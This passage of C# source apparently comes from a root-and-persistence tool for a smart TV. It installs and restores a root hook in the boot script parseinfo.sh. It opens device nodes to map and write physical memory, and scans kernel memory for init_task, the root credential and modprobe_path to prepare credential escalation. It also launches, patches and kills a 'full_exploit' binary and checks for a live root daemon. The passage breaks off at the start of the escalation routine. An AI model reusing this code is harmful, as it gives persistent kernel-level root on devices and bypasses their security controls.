                    "echo '---hook---'; cd /opt/etc; ls -lZ parseinfo.sh parseinfo.sh.vendor parseinfo.sh.physmap-orig 2>&1; ls -l root-hooks.d 2>&1; ls -l parseinfo.sh 2>&1\n" +
                    "echo '---pid1---'; cat /proc/1/comm 2>&1; cut -d' ' -f1 /proc/uptime 2>&1\n" +
                    "echo '---athub---'; systemctl is-enabled AT-HUB.service 2>&1; systemctl is-active AT-HUB.service 2>&1; systemctl show -p ActiveState -p SubState -p Result -p ExecMainStatus -p ConditionResult -p ExecMainStartTimestampMonotonic AT-HUB.service 2>&1 | tr '\\n' ' '; echo\n" +
                    "echo '---markers---'\n" +
                    "for f in /tmp/vetro-persist-boot.txt /opt/etc/persist-boot.txt /opt/usr/media/vprobe/persist-boot.txt /opt/usr/home/owner/content/Documents/vetro-persist-boot.txt; do printf '%s: ' \"$f\"; cat \"$f\" 2>&1; echo; done\n" +
                    "rm -f /tmp/vpp-mark-pre.txt /opt/usr/media/vprobe/persist-boot-pre.txt\n" +
                    "cp /tmp/vetro-persist-boot.txt /tmp/vpp-mark-pre.txt 2>/dev/null\n" +
                    "cp /opt/usr/media/vprobe/persist-boot.txt /opt/usr/media/vprobe/persist-boot-pre.txt 2>/dev/null\n" +
                    "if [ -f /tmp/vpp-mark-pre.txt ] || [ -f /opt/usr/media/vprobe/persist-boot-pre.txt ]; then RC=skip; : > /tmp/vpp-hookrun.out; echo '---run--- skipped (boot marker already present)'; else echo '---run---'; if [ -f /opt/etc/root-hooks.d/41-vetro-persist.sh ]; then /usr/bin/awk -f /opt/etc/root-hooks.d/41-vetro-persist.sh > /tmp/vpp-hookrun.out 2>&1; RC=$?; elif [ -x /opt/etc/parseinfo.sh ]; then /opt/etc/parseinfo.sh > /tmp/vpp-hookrun.out 2>&1; RC=$?; else /usr/bin/awk -f /opt/etc/parseinfo.sh > /tmp/vpp-hookrun.out 2>&1; RC=$?; fi; echo rc=$RC; head -c 160 /tmp/vpp-hookrun.out 2>/dev/null; echo; fi\n" +
                    "echo '---after---'; cat /tmp/vetro-persist-boot.txt 2>&1; echo\n" +
                    "{\n" +
                    "UP=$(cut -d' ' -f1 /proc/uptime 2>/dev/null)\n" +
                    "P1=$(cat /proc/1/comm 2>/dev/null)\n" +
                    "EN=$(systemctl is-enabled AT-HUB.service 2>&1)\n" +
                    "ATH=$(systemctl show -p ActiveState -p SubState -p Result -p ExecMainStatus AT-HUB.service 2>&1 | sed 's/^ActiveState=/st=/;s/^SubState=/sub=/;s/^Result=/res=/;s/^ExecMainStatus=/ex=/' | tr '\\n' ',')\n" +
                    "HK=$(cd /opt/etc && ls -lZ parseinfo.sh 2>/dev/null | tr -s ' ')\n" +
                    "[ -z \"$HK\" ] && HK=$(cd /opt/etc && ls -l parseinfo.sh 2>&1 | tr -s ' ')\n" +
                    "BK=$(wc -c 2>/dev/null < /opt/etc/parseinfo.sh.vendor)\n" +
                    "[ -f /opt/etc/parseinfo.sh.vendor ] || BK=$(wc -c 2>/dev/null < /opt/etc/parseinfo.sh.physmap-orig)\n" +
                    "MK=$(cat /tmp/vpp-mark-pre.txt 2>/dev/null || echo NO)\n" +
                    "MO=$(cat /opt/usr/media/vprobe/persist-boot-pre.txt 2>/dev/null || echo NO)\n" +
                    "if [ \"$MO\" = \"$MK\" ] && [ \"$MK\" != NO ]; then MO=same; fi\n" +
                    "MP=$(cat /tmp/vetro-persist-boot.txt 2>/dev/null || echo NO)\n" +
                    "if [ \"$MK\" != NO ] && [ \"$MP\" = \"$MK\" ]; then MP=same; fi\n" +
                    "RO=$(head -c 40 /tmp/vpp-hookrun.out 2>/dev/null | tr '\\n' ' ')\n" +
                    "printf 'up=%ss pid1=%s\\n' \"$UP\" \"$P1\"\n" +
                    "printf 'athub en=%s %s\\n' \"$EN\" \"$ATH\"\n" +
                    "printf 'hook=%s bak=%s\\n' \"$HK\" \"$BK\"\n" +
                    "printf 'pre_tmp=%s pre_opt=%s\\n' \"$MK\" \"$MO\"\n" +
                    "printf 'run_rc=%s post=%s out=%s\\n' \"$RC\" \"$MP\" \"$RO\"\n" +
                    "} > /tmp/vpp-diag-c.txt 2>&1\n";
                int sysRc = Native.system(sh + " > /tmp/vpp-diag.txt 2>&1");
                string full = "";
                try { full = File.ReadAllText("/tmp/vpp-diag.txt"); } catch { full = "no diag file"; }
                try { File.WriteAllText("/opt/usr/media/vprobe/persist-diag.txt", full); } catch { }
                try { File.WriteAllText("/opt/usr/home/owner/content/Documents/vetro-persist-diag.txt", full); } catch { }
                string c = "";
                try { c = File.ReadAllText("/tmp/vpp-diag-c.txt"); } catch { }
                if (c.Length == 0)
                {
                    string f = full.Replace("\r", "").Replace("\n", " | ");
                    if (f.Length > 300) f = f.Substring(0, 300) + "...";
                    return "DIAG: no compact output (sys=" + sysRc + ") full=" + f;
                }
                c = c.Trim().Replace("\r", "").Replace("\n", " | ");
                if (c.Length > 420) c = c.Substring(0, 420) + "...";
                return "DIAG: " + c;
            }
            catch (Exception e) { return "DIAG-ERROR " + e.GetType().Name + ": " + e.Message; }
        }

        private static void CleanupDaemon()
        {
            try
            {
                if (File.Exists(DAEMON) && File.ReadAllText(DAEMON).IndexOf("Vetro physmap root agent daemon", StringComparison.Ordinal) >= 0)
                    File.Delete(DAEMON);
                if (File.Exists(HOOK_DAEMON)) File.Delete(HOOK_DAEMON);
            }
            catch { }
        }

        internal static string Restore()
        {
            if (!File.Exists(HOOK)) return "RESTORE=NO-FILE (" + HOOK + " missing; no change)";
            string curText = Encoding.UTF8.GetString(File.ReadAllBytes(HOOK));
            bool ownFile = File.Exists(HOOK_FILE);
            bool legacySingle = curText.IndexOf(MARK, StringComparison.Ordinal) >= 0;
            if (!ownFile && !legacySingle)
                return "RESTORE=NOT-OUR-HOOK (no change)";
            if (ownFile)
            {
                try { File.Delete(HOOK_FILE); }
                catch { return "RESTORE=FAILED-VERIFY (hook file delete failed)"; }
            }
            bool others = false;
            try { if (Directory.Exists(HOOK_DIR)) others = Directory.GetFiles(HOOK_DIR, "*.sh").Length > 0; }
            catch { }
            bool dispatcher = curText.IndexOf(DISPATCHER_MARK, StringComparison.Ordinal) >= 0;
            if (others)
            {
                if (!dispatcher)
                {
                    try
                    {
                        byte[] db = new UTF8Encoding(false).GetBytes(DispatcherScript());
                        string dtmp = HOOK + ".vetro.tmp";
                        File.WriteAllBytes(dtmp, db);
                        Native.chmod(dtmp, 511);
                        File.Move(dtmp, HOOK, true);
                        Native.chmod(HOOK, 511);
                    }
                    catch { }
                }
                CleanupDaemon();
                return "RESTORE=OK other-hooks";
            }
            try { Directory.Delete(HOOK_DIR, false); } catch { }
            if (!dispatcher && !legacySingle)
            {
                CleanupDaemon();
                return "RESTORE=OK hook-file-removed";
            }
            string[] cands = { BAK, UPDATE_OLD_BAK, OLD_BAK };
            byte[] bak = null;
            foreach (string c in cands)
            {
                try
                {
                    if (!File.Exists(c)) continue;
                    byte[] cb = File.ReadAllBytes(c);
                    if (HasToolMarker(Encoding.UTF8.GetString(cb))) continue;
                    bak = cb; break;
                }
                catch { }
            }
            if (bak == null)
            {
                CleanupDaemon();
                return "RESTORE=NO-BACKUP (hook file removed)";
            }
            byte[] after;
            try
            {
                string tmp = HOOK + ".vetro.tmp";
                File.WriteAllBytes(tmp, bak);
                Native.chmod(tmp, 511);
                File.Move(tmp, HOOK, true);
                Native.chmod(HOOK, 511);
                after = File.ReadAllBytes(HOOK);
            }
            catch { return "RESTORE=FAILED-VERIFY"; }
            bool same = BytesEqual(after, bak);
            if (!same) return "RESTORE=FAILED-VERIFY";
            CleanupDaemon();
            return "RESTORE=OK sha=" + Sha256Hex(after).Substring(0, 16) + " size=" + after.Length;
        }
    }

    internal static class Payload
    {
        internal static bool ServiceMode = false;
        internal static string WorkDir = "/dev/shm/xrun";
        // Whatever variant the run settled on, so the bundle name can say it without re-probing the TV.
        internal static string VariantName = "";
        private const int O_RDWR = 2, O_NONBLOCK = 0x800, O_CLOEXEC = 0x80000, PROT_RW = 3, MAP_SHARED = 1;
        private static readonly StringBuilder Log = new StringBuilder();
        // One place to bump: the screen header, the RUNNING banner and the report line all read this.
        internal const string BuildVersion = "2.12.33";
        internal static string ScreenText = "VPPP " + BuildVersion + " RUNNING";
        internal static string ProbeHint = "";
        private static void Say(string s) { Log.AppendLine(s); try { File.WriteAllText("/tmp/vetro-physmap-persist.txt", Log.ToString()); } catch { } }

        private sealed class MemRange { public uint s, e; }
        private static bool ParseMemTokens(string bootargs, List<MemRange> ranges, out uint firstStart)
        {
            firstStart = 0; if (string.IsNullOrEmpty(bootargs)) return false;
            ulong bestBase = ulong.MaxValue; bool any = false;
            foreach (string rawTok in bootargs.Split(' '))
            {
                string tok = rawTok.Trim();
                if (tok.Length == 0 || !tok.StartsWith("mem=")) continue;
                string t = tok.Substring(4);
                int at = t.IndexOf('@');
                if (at <= 0) continue;
                string szS = t.Substring(0, at), bsS = t.Substring(at + 1);
                if (!szS.EndsWith("M") || !bsS.EndsWith("M")) continue;
                ulong sz, bs;
                if (!ulong.TryParse(szS.Substring(0, szS.Length - 1), out sz)) continue;
                if (!ulong.TryParse(bsS.Substring(0, bsS.Length - 1), out bs)) continue;
                ulong baseA = bs * 1024UL * 1024UL, sizeB = sz * 1024UL * 1024UL;
                if (baseA > 0xffffffffUL) continue;
                var r = new MemRange();
                r.s = (uint)baseA; r.e = (uint)Math.Min((ulong)0x100000000UL, baseA + sizeB);
                ranges.Add(r);
                if (baseA < bestBase) bestBase = baseA;
                any = true;
            }
            if (!any) return false;
            firstStart = (uint)bestBase;
            return true;
        }
        private static bool InsideRam(List<MemRange> ranges, bool haveMem, uint phys, int len)
        {
            if (!haveMem) return true;
            ulong p = phys, e = (ulong)phys + (ulong)len;
            if (e > 0x100000000UL) return false;
            foreach (var r in ranges) if (p >= r.s && e <= r.e) return true;
            return false;
        }

        // The first page the walk reads after an image hit is relative to that hit, not a fixed address.
        internal static uint WalkSecondPage(uint basePage)
        {
            return basePage + 0x16000u;
        }

        private static K.Variant SigVariant(byte[] page)
        {
            uint w0 = BitConverter.ToUInt32(page, 0), w1 = BitConverter.ToUInt32(page, 4);
            uint w2 = BitConverter.ToUInt32(page, 8), w3 = BitConverter.ToUInt32(page, 12);
            foreach (var v in K.VARIANTS)
                if (w0 == v.S0 && w1 == v.S1 && w2 == v.S2 && w3 == v.S3) return v;
            if ((w0 & 0xff000000u) == 0xeb000000u && (w1 != 0u || w2 != 0u || w3 != 0u))
            {
                var dv = new K.Variant("DYN-1722.0", w0, w1, w2, w3, 0, 0, 0);
                dv.Dynamic = true;
                return dv;
            }
            return null;
        }
        private static ulong ReadBE64(byte[] b, int o)
        {
            return ((ulong)b[o] << 56) | ((ulong)b[o + 1] << 48) | ((ulong)b[o + 2] << 40) | ((ulong)b[o + 3] << 32)
                 | ((ulong)b[o + 4] << 24) | ((ulong)b[o + 5] << 16) | ((ulong)b[o + 6] << 8) | (ulong)b[o + 7];
        }
        // On 1722.1 the DTB bootargs carry no mem= tokens; the RAM ranges are in the memory@*/reg nodes instead.
        private static bool ReadDtbMemory(List<MemRange> ranges, out uint firstStart)
        {
            firstStart = 0; bool any = false; ulong best = ulong.MaxValue;
            foreach (string root in new[] { "/proc/device-tree", "/sys/firmware/devicetree/base" })
            {
                try
                {
                    if (!Directory.Exists(root)) continue;
                    foreach (string d in Directory.GetDirectories(root))
                    {
                        if (!Path.GetFileName(d).StartsWith("memory")) continue;
                        string reg = Path.Combine(d, "reg");
                        if (!File.Exists(reg)) continue;
                        byte[] b = File.ReadAllBytes(reg);
                        for (int i = 0; i + 16 <= b.Length; i += 16)
                        {
                            ulong baseA = ReadBE64(b, i), sz = ReadBE64(b, i + 8);
                            if (baseA >= 0x100000000UL || sz == 0) continue;
                            var r = new MemRange();
                            r.s = (uint)baseA;
                            r.e = (uint)Math.Min(0x100000000UL, baseA + Math.Min(sz, 0x100000000UL));
                            if (r.e <= r.s) continue;
                            bool dup = false;
                            foreach (var x in ranges) if (x.s == r.s && x.e == r.e) dup = true;
                            if (!dup) ranges.Add(r);
                            if (baseA < best) { best = baseA; firstStart = (uint)baseA; }
                            any = true;
                        }
                    }
                }
                catch { }
                if (any) break;
            }
            return any;
        }
        private static string ReadComm(PhysMem mem, uint phys)
        {
            byte[] b = mem.ReadBytes(phys, 16);
            int n = 0; while (n < 16 && b[n] != 0) n++;
            return Encoding.ASCII.GetString(b, 0, n);
        }
        private static string RawHex16(PhysMem mem, uint phys)
        {
            try { return BitConverter.ToString(mem.ReadBytes(phys, 16)).Replace("-", ""); }
            catch { return "ERR(e" + mem.LastMmapErrno + ")"; }
        }
        private static string ProbeOtherNodes(out string detail)
        {
            string[] paths = {
                "/dev/sdp_mem", "/dev/sdp_hwmem", "/dev/fuse", "/dev/mali0", "/dev/dmabuf_kds", "/dev/eeprom", "/dev/uinput",
                "/dev/i2c-6", "/dev/i2c-7", "/dev/tztv_tcon", "/dev/tztv_frc", "/dev/snd/timer",
                "/dev/micom-cec", "/dev/ethernet-switch", "/dev/bptime", "/dev/umplock"
            };
            var det = new StringBuilder();
            var order = new List<string>();
            var groups = new Dictionary<string, List<string>>();
            foreach (string path in paths)
            {
                string nm = Path.GetFileName(path);
                if (nm == "timer") nm = "sndtimer";
                if (nm == "ethernet-switch") nm = "ethsw";
                if (nm == "dmabuf_kds") nm = "dmabuf";
                string o, m, i;
                int fd = Native.open(path, 2 | 0x800);
                string how = "rw";
                if (fd < 0)
                {
                    int oe = Native.Errno();
                    int fd2 = Native.open(path, 0x800);
                    if (fd2 >= 0) { fd = fd2; how = "r"; o = "0/e0"; }
                    else o = "-1/e" + oe;
                }
                else o = "0/e0";
                if (fd >= 0)
                {
                    string mrd;
                    IntPtr p = Native.mmap64(IntPtr.Zero, (UIntPtr)0x1000, 1, MAP_SHARED, fd, 0);
                    if (p == new IntPtr(-1) || p == IntPtr.Zero) mrd = "-1/e" + Native.Errno();
                    else { Native.munmap(p, (UIntPtr)0x1000); mrd = "0/e0"; }
                    string mrw;
                    p = Native.mmap64(IntPtr.Zero, (UIntPtr)0x1000, PROT_RW, MAP_SHARED, fd, 0);
                    if (p == new IntPtr(-1) || p == IntPtr.Zero) mrw = "-1/e" + Native.Errno();
                    else { Native.munmap(p, (UIntPtr)0x1000); mrw = "0/e0"; }
                    m = mrd.StartsWith("0") ? mrd : (mrw.StartsWith("0") ? mrw : mrd);
                    int rc = Native.ioctl(fd, 0, IntPtr.Zero);
                    i = rc < 0 ? ("-1/e" + Native.Errno()) : "0/e0";
                    det.AppendLine("NODE " + path + " open(" + how + ")=" + o + " mmapR=" + mrd + " mmapRW=" + mrw + " ioctl0=" + i);
                    Native.close(fd);
                }
                else
                {
                    m = "sk"; i = "sk";
                    det.AppendLine("NODE " + path + " open(rw)=" + o + " open(r)=fail mmap=sk ioctl=sk");
                }
                string key = "o" + CompactRes(o) + ",m" + CompactRes(m) + ",i" + CompactRes(i);
                if (!groups.ContainsKey(key)) { groups[key] = new List<string>(); order.Add(key); }
                groups[key].Add(nm);
            }
            detail = det.ToString();
            var sb = new StringBuilder();
            foreach (string k in order)
            {
                if (sb.Length > 0) sb.Append(" ");
                sb.Append(string.Join(",", groups[k].ToArray())).Append("=").Append(k);
            }
            return "NODES " + sb.ToString();
        }
        private static string CompactRes(string s)
        {
            if (s.StartsWith("0")) return "0";
            if (s.StartsWith("-1/e")) return "-" + s.Substring(4);
            return s;
        }
        private const uint MODPROBE_PATH_VA_PTMU = 0xC08A6F80u;
        private static string ReadSysctlModprobe()
        {
            try { return File.ReadAllText("/proc/sys/kernel/modprobe").Trim(); }
            catch (Exception e) { return "err:" + e.GetType().Name; }
        }
        private static string SdpHwmemWrite(uint phys, byte[] data)
        {
            int fd = Native.open("/dev/sdp_hwmem", 2 | 0x800);
            if (fd < 0) return "open=-1/e" + Native.Errno();
            try
            {
                int done = 0;
                while (done < data.Length)
                {
                    uint p = phys + (uint)done;
                    uint page = p & 0xfffff000u;
                    IntPtr mp = Native.mmap64(IntPtr.Zero, (UIntPtr)0x1000, 3, 1, fd, (long)page);
                    if (mp == new IntPtr(-1) || mp == IntPtr.Zero) return "mmap=-1/e" + Native.Errno();
                    int n = Math.Min(data.Length - done, 0x1000 - (int)(p & 0xfffu));
                    Marshal.Copy(data, done, new IntPtr(mp.ToInt64() + (int)(p & 0xfffu)), n);
                    Native.munmap(mp, (UIntPtr)0x1000);
                    done += n;
                }
                return "ok";
            }
            finally { Native.close(fd); }
        }
        private static string CveBrief(string path, int maxChars)
        {
            try
            {
                if (!File.Exists(path))
                {
                    int fd = Native.open(path, 0);
                    if (fd >= 0) Native.close(fd);
                    else { int en = Native.Errno(); return "NOFILE:" + (en == 13 ? "EACCES" : ("e" + en)); }
                }
                string[] lines = File.ReadAllText(path).Split('\n');
                var keep = new List<string>();
                for (int i = 0; i < lines.Length; i++)
                {
                    string s = lines[i].Trim();
                    if (s.Length == 0) continue;
                    if (s.StartsWith("DAEMON_OP=")) continue;
                    keep.Add(s);
                }
                if (keep.Count == 0) return "EMPTY";
                string joined = string.Join(" ", keep.ToArray());
                if (joined.Length > maxChars)
                {
                    int head = (maxChars * 2) / 3;
                    int tail = maxChars - head - 2;
                    if (tail < 10) tail = 10;
                    joined = joined.Substring(0, head) + ".." + joined.Substring(joined.Length - tail);
                }
                return joined;
            }
            catch (Exception e) { return "ERR:" + e.GetType().Name; }
        }
        private static int RunExploitDirect(string path, string work, string outPath)
        {
            try
            {
                var psi = new ProcessStartInfo();
                psi.FileName = path;
                psi.WorkingDirectory = work;
                psi.UseShellExecute = false;
                psi.CreateNoWindow = true;
                using (var p = Process.Start(psi))
                {
                    if (p == null) { try { File.WriteAllText(outPath, "RC=spawn-null\n"); } catch { } return -99; }
                    bool exited = p.WaitForExit(90000);
                    int rc = -124;
                    if (exited) rc = p.ExitCode;
                    else { try { p.Kill(); } catch { } }
                    try { File.WriteAllText(outPath, "RC=" + rc + "\n"); } catch { }
                    return rc;
                }
            }
            catch (Exception e)
            {
                try { File.WriteAllText(outPath, "EXECERR=" + e.GetType().Name + ":" + e.Message + "\n"); } catch { }
                return -97;
            }
        }
        private static string CvePick(string path, string[] needles, int maxChars)
        {
            try
            {
                if (!File.Exists(path)) return "NOFILE";
                string[] lines = File.ReadAllText(path).Split('\n');
                var keep = new List<string>();
                for (int i = 0; i < lines.Length; i++)
                {
                    string s = lines[i].Trim();
                    if (s.Length == 0) continue;
                    for (int j = 0; j < needles.Length; j++)
                        if (s.StartsWith(needles[j])) { keep.Add(s); break; }
                }
                if (keep.Count == 0) return "NONE";
                string joined = string.Join(" ", keep.ToArray());
                if (joined.Length > maxChars) joined = joined.Substring(0, maxChars) + "..";
                return joined;
            }
            catch (Exception e) { return "ERR:" + e.GetType().Name; }
        }
        private static string CveOut(string path, int maxChars)
        {
            try
            {
                if (!File.Exists(path))
                {
                    int fd = Native.open(path, 0);
                    if (fd >= 0) Native.close(fd);
                    else { int en = Native.Errno(); return "out=NOFILE:" + (en == 13 ? "EACCES" : ("e" + en)); }
                }
                string t = File.ReadAllText(path).Replace("\r", " ").Replace("\n", " ").Trim();
                if (t.Length == 0) return "out=EMPTY";
                if (t.Length > maxChars) t = t.Substring(0, maxChars);
                return "out=" + t;
            }
            catch (Exception e) { return "out=ERR:" + e.GetType().Name; }
        }
        private static string NewWorkDir(int attempt)
        {
            for (int i = 0; i < 64; i++)
            {
                int r = (Environment.TickCount & 0xffff) ^ (Native.getpid() * 7) ^ (attempt * 0x123) ^ (i * 0x9e37);
                string d = "/dev/shm/x" + ((r >> 4) & 0xfff).ToString("x3");
                if (d.Length != 13) continue;
                if (!Directory.Exists(d)) return d;
            }
            return "/dev/shm/xr" + (attempt & 0xff).ToString("x2");
        }
        private static byte[] PatchExploitWorkDir(byte[] elf, string work)
        {
            try
            {
                byte[] oldb = Encoding.ASCII.GetBytes("/dev/shm/xrun");
                byte[] newb = Encoding.ASCII.GetBytes(work);
                if (oldb.Length != newb.Length || newb.Length != 13) return null;
                byte[] b = (byte[])elf.Clone();
                int n = 0;
                for (int i = 0; i + oldb.Length <= b.Length; i++)
                {
                    bool m = true;
                    for (int j = 0; j < oldb.Length; j++) if (b[i + j] != oldb[j]) { m = false; break; }
                    if (!m) continue;
                    Buffer.BlockCopy(newb, 0, b, i, newb.Length);
                    n++;
                    i += oldb.Length - 1;
                }
                return n > 0 ? b : null;
            }
            catch { return null; }
        }
        private static int KillStaleExploitProcs()
        {
            int n = 0;
            try
            {
                uint me = Native.getuid(); int self = Native.getpid();
                foreach (string d in Directory.GetDirectories("/proc"))
                {
                    int pid;
                    if (!int.TryParse(Path.GetFileName(d), out pid) || pid <= 1 || pid == self) continue;
                    try
                    {
                        string comm = File.ReadAllText(d + "/comm").Trim();
                        if (comm != "full_exploit") continue;
                        uint u = 99999;
                        foreach (string l in File.ReadAllLines(d + "/status"))
                            if (l.StartsWith("Uid:"))
                            {
                                string[] pp = l.Split(new char[] { ' ', '\t' }, StringSplitOptions.RemoveEmptyEntries);
                                if (pp.Length > 1) uint.TryParse(pp[1], out u);
                                break;
                            }
                        if (u != me) continue;
                        if (Native.kill(pid, 9) == 0) n++;
                    }
                    catch { }
                }
            }
            catch { }
            return n;
        }
        private static int CleanupOwnMsgQueues()
        {
            int n = 0;
            try
            {
                if (!File.Exists("/proc/sysvipc/msg")) return 0;
                uint me = Native.getuid();
                string[] lines = File.ReadAllLines("/proc/sysvipc/msg");
                for (int i = 1; i < lines.Length; i++)
                {
                    string[] pp = lines[i].Split(new char[] { ' ', '\t' }, StringSplitOptions.RemoveEmptyEntries);
                    if (pp.Length < 8) continue;
                    int id; uint uid;
                    if (!int.TryParse(pp[1], out id)) continue;
                    if (!uint.TryParse(pp[7], out uid) || uid != me) continue;
                    if (Native.msgctl(id, 0, IntPtr.Zero) == 0) n++;
                }
            }
            catch { }
            return n;
        }
        private static bool ExistingRootAgent(out string info)
        {
            info = "";
            try
            {
                string st = "";
                bool fresh = false;
                string sp = "/opt/usr/media/vprobe/root-agent-status.txt";
                try
                {
                    if (File.Exists(sp))
                    {
                        st = File.ReadAllText(sp).Trim();
                        fresh = Math.Abs((DateTime.Now - File.GetLastWriteTime(sp)).TotalSeconds) <= 20.0;
                    }
                }
                catch { }
                if (Persist.LiveRootDaemon())
                {
                    info = st.Length > 160 ? st.Substring(0, 160) : st;
                    if (info.Length == 0) info = "live root daemon";
                    return true;
                }
                if (!fresh || st.IndexOf("uid=0") < 0) return false;
                Match mp = Regex.Match(st, @"pid=(\d+)");
                int pid;
                if (!mp.Success || !int.TryParse(mp.Groups[1].Value, out pid) || pid <= 1) return false;
                bool alive = false;
                foreach (string l in File.ReadAllLines("/proc/" + pid + "/status"))
                    if (l.StartsWith("Uid:"))
                    {
                        string[] pp = l.Split(new char[] { ' ', '\t' }, StringSplitOptions.RemoveEmptyEntries);
                        if (pp.Length > 1 && pp[1] == "0") alive = true;
                        break;
                    }
                if (!alive) return false;
                info = st.Length > 160 ? st.Substring(0, 160) : st;
                return true;
            }
            catch { return false; }
        }
        internal static void CrashBreadcrumb(string stage)
        {
            string line = DateTime.UtcNow.ToString("yyyy-MM-dd HH:mm:ss") + "Z " + stage + "\n";
            foreach (string d in new[] { "/opt/usr/media/vprobe", "/opt/usr/home/owner/share", "/tmp" })
            {
                try { File.AppendAllText(d + "/vetro-boot-breadcrumb.txt", line); } catch { }
            }
        }
        private static bool DiscoverDynamic(PhysMem mem, uint basePhys, uint delta, out uint initTaskVirt, out uint initCredVirt, out uint modprobeVirt, out uint tasksOff, out uint realCredOff, out uint credOff, out uint commOff, out uint pidOff, out string diag)
        {
            initTaskVirt = 0; initCredVirt = 0; modprobeVirt = 0;
            tasksOff = 0x234u; realCredOff = 0x3e4u; credOff = 0x3e8u; commOff = 0x3f0u; pidOff = 0x2e0u;
            byte[] expectedCaps = { 0xff,0xff,0xff,0xff,0x3f,0,0,0, 0xff,0xff,0xff,0xff,0x3f,0,0,0, 0xff,0xff,0xff,0xff,0x3f,0,0,0, 0,0,0,0,0,0,0,0 };
            byte[] sw = Encoding.ASCII.GetBytes("swapper");
            byte[] modStr = Encoding.ASCII.GetBytes("/sbin/modprobe");
            try
            {
                for (uint off = 0x700000u; off < 0xC00000u; off += 0x1000u)
                {
                    uint pagePhys = basePhys + off;
                    byte[] pg = mem.ReadBytes(pagePhys, 0x1000);
                    for (int i = 0; i + sw.Length < pg.Length; i++)
                    {
                        bool match = true;
                        for (int j = 0; j < sw.Length; j++) if (pg[i + j] != sw[j]) { match = false; break; }
                        if (!match) continue;
                        if (i >= 0x3f0 && i + sw.Length < pg.Length && pg[i + sw.Length] != 0 && pg[i + sw.Length] != '/') continue;
                        if (i < 0x3f0) continue;
                        uint commPhys = pagePhys + (uint)i;
                        uint candPhys = commPhys - 0x3f0u;
                        byte[] cm = mem.ReadBytes(candPhys + 0x3f0u, 16);
                        string cs = Encoding.ASCII.GetString(cm).TrimEnd('\0');
                        if (cs != "swapper" && cs != "swapper/0") continue;
                        // 1) standard 5.4.77/5.4.249/5.4.261 layout (cred pair + tasks)
                        bool stdOk = false;
                        uint cV = mem.Read32(candPhys + 0x3e8u);
                        uint rcV = mem.Read32(candPhys + 0x3e4u);
                        if (K.IsLowmem(cV) && cV == rcV && (cV & 3u) == 0)
                        {
                            uint cPh = cV - delta;
                            uint u = mem.Read32(cPh + 4), g = mem.Read32(cPh + 8);
                            byte[] caps = mem.ReadBytes(cPh + K.CRED_CAPS_OFF, K.CAPS_LEN);
                            bool capOk = (u == 0u && g == 0u);
                            for (int j = 0; j < K.CAPS_LEN && capOk; j++) if (caps[j] != expectedCaps[j]) capOk = false;
                            if (capOk)
                            {
                                uint mV = cV + 0x400u;
                                byte[] mb = mem.ReadBytes(mV - delta, 16);
                                bool modOk = true;
                                for (int j = 0; j < modStr.Length; j++) if (mb[j] != modStr[j]) { modOk = false; break; }
                                if (!modOk)
                                {
                                    for (int j = 0x1000; j < 0x4000; j += 4)
                                    {
                                        uint tryPh = cPh + 0x400u - 0x1000u + (uint)j;
                                        byte[] tb = mem.ReadBytes(tryPh, 16);
                                        bool tm = true;
                                        for (int k = 0; k < modStr.Length; k++) if (tb[k] != modStr[k]) { tm = false; break; }
                                        if (tm) { modprobeVirt = tryPh + delta; modOk = true; break; }
                                    }
                                }
                                else modprobeVirt = mV;
                                if (modOk)
                                {
                                    uint pid = mem.Read32(candPhys + 0x2e0u);
                                    if (pid == 0u)
                                    {
                                        initTaskVirt = candPhys + delta;
                                        initCredVirt = cV;
                                        diag = "DYN-1722.0 std sig=0x" + mem.Read32(basePhys).ToString("x8") + " task=0x" + initTaskVirt.ToString("x8") + " cred=0x" + initCredVirt.ToString("x8") + " mod=0x" + modprobeVirt.ToString("x8");
                                        return true;
                                    }
                                }
                            }
                        }
                        // 2) flexible layout: locate real_cred/cred pair after comm, then tasks list head
                        int maxRel = 0x500;
                        for (int rel = 0x300; rel < maxRel; rel += 4)
                        {
                            uint posPh = candPhys + (uint)rel;
                            uint p = mem.Read32(posPh), q = mem.Read32(posPh + 4);
                            if (p != q || !K.IsLowmem(p) || (p & 3u) != 0) continue;
                            uint cPh = p - delta;
                            uint u = mem.Read32(cPh + 4), g = mem.Read32(cPh + 8);
                            if (u != 0u || g != 0u) continue;
                            byte[] caps = mem.ReadBytes(cPh + K.CRED_CAPS_OFF, K.CAPS_LEN);
                            bool capOk = true;
                            for (int j = 0; j < K.CAPS_LEN; j++) if (caps[j] != expectedCaps[j]) { capOk = false; break; }
                            if (!capOk) continue;
                            uint modV = 0; bool modOk = false;
                            byte[] mb = mem.ReadBytes(cPh + 0x400u, 16);
                            bool direct = true;
                            for (int j = 0; j < modStr.Length; j++) if (mb[j] != modStr[j]) { direct = false; break; }
                            if (direct) { modV = p + 0x400u; modOk = true; }
                            else
                            {
                                for (int j = -0x1000; j < 0x3000; j += 4)
                                {
                                    uint tp = cPh + 0x400u + (uint)j;
                                    byte[] tb = mem.ReadBytes(tp, 16);
                                    bool tm = true;
                                    for (int k = 0; k < modStr.Length; k++) if (tb[k] != modStr[k]) { tm = false; break; }
                                    if (tm) { modV = tp + delta; modOk = true; break; }
                                }
                            }
                            if (!modOk) continue;
                            uint taskVirt = candPhys + delta;
                            uint tOff = 0;
                            for (uint o = 0x100u; o <= 0x400u; o += 4)
                            {
                                uint nx = mem.Read32(candPhys + o), pv = mem.Read32(candPhys + o + 4);
                                if (!K.IsLowmem(nx) || !K.IsLowmem(pv) || (nx & 3u) != 0 || (pv & 3u) != 0) continue;
                                try
                                {
                                    uint np = nx - delta, pp = pv - delta;
                                    if (mem.Read32(np + 4) == taskVirt + o && mem.Read32(pp) == taskVirt + o) { tOff = o; break; }
                                }
                                catch { }
                            }
                            if (tOff == 0u) continue;
                            initTaskVirt = taskVirt; initCredVirt = p; modprobeVirt = modV;
                            tasksOff = tOff; realCredOff = (uint)rel; credOff = (uint)rel + 4u; commOff = 0x3f0u; pidOff = 0u;
                            diag = "DYN-1722.0 flex sig=0x" + mem.Read32(basePhys).ToString("x8") + " task=0x" + initTaskVirt.ToString("x8") + " cred=0x" + initCredVirt.ToString("x8") + " mod=0x" + modprobeVirt.ToString("x8") + " tasks=0x" + tasksOff.ToString("x") + " credOff=0x" + realCredOff.ToString("x");
                            return true;
                        }
                    }
                }
            }
            catch (Exception e) { diag = "DYN scan ERR " + e.GetType().Name + ": " + e.Message; return false; }
            diag = "DYN init_task not found (scan 0x700000-0xc00000 base=0x" + basePhys.ToString("x8") + " delta=0x" + delta.ToString("x8") + ")";
            return false;
        }
        private static string RunCveEscalate(PhysMem mem, uint delta, uint credPhys, byte[] caps, out bool rootNow)
        {
            rootNow = false;
            var sc = new StringBuilder();
